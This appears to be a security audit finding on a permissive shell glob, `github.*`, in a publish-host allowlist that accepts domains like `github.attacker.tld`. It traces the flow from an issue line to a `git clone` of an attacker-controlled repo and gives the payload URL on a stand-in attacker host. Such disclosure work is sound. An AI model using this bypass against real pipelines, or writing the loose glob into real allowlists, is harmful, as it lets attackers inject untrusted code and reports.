# VULN-049: The publish-host allowlist glob `github.*` accepts attacker domains such as `github.attacker.tld`

- **Phase 2b ID**: CAND-079
- **CWE**: CWE-346 (Origin Validation Error) / CWE-183 (Permissive List of Allowed Inputs)
- **Severity**: Low (downgraded from Medium)
- **Preconditions**: As VULN-011: in-place mode, and an attacker-controlled `Full report:` line in a labeled issue. The attacker owns a domain that starts with `github.` (e.g. `github.attacker.tld`) and serves a git repo over https.
- **Gate / caveat**: Today this adds nothing beyond VULN-011, because any github.com repo is already accepted. It becomes the residual bypass once VULN-011 is fixed by binding owner/repo but not the host. The copy of the glob in detect_mode.sh:72-74 only classifies the operator's own origin, so it is not attacker-selected.

## Static Data Flow Trace

1. **ENTRY**: Issue body line `Full report: https://github.attacker.tld/mallory/reports/blob/main/victim-org/app/t/c/r/README.md`.
2. **PROPAGATION**: parse_issues.md:363 `PUBLISH_REPO="${REPORT_URL%%/blob/*}"` gives `https://github.attacker.tld/mallory/reports`. :377-379 hand-parses the host as `github.attacker.tld`.
3. **CHECK**: parse_issues.md:386-387
   ```bash
   case "$PUBLISH_HOST" in
       github.com|*.github.com|github.*) ;;
   ```
   `github.*` matches `github.attacker.tld`. The glob is unanchored with respect to the configured `github.host` (config.json:3).
4. **SINK**: :407-410 `git clone https://github.attacker.tld/mallory/reports .vulnhunter-fix/publish/repo`. REPORT_PATH is then used as the trusted report, with the same downstream effects as VULN-011 (the attacker's findings, PoCs and exploit tests reach the workers).
5. **IMPACT**: The attacker picks the report source (see VULN-011 impact) even after owner/repo binding, as long as the host is not also bound.

## Payload

- URL: `https://github.attacker.tld/mallory/reports/blob/main/victim-org/app/t/c/r/README.md`
- Literal value that reaches the clone sink: `https://github.attacker.tld/mallory/reports`

## Exploit test

`exploit_tests/test_vuln_049_github_host_glob.py` runs the verbatim Step 4 block. It includes a control case in which `attacker.example` is rejected, and shows that `github.attacker.tld` is cloned and trusted.

---

**Report footer.** Exploit test: [test_vuln_049_github_host_glob.py](../exploit_tests/test_vuln_049_github_host_glob.py) (NOT RUN: read-only scan, static verdict PASS) | Back to report: [../README.md](../README.md)
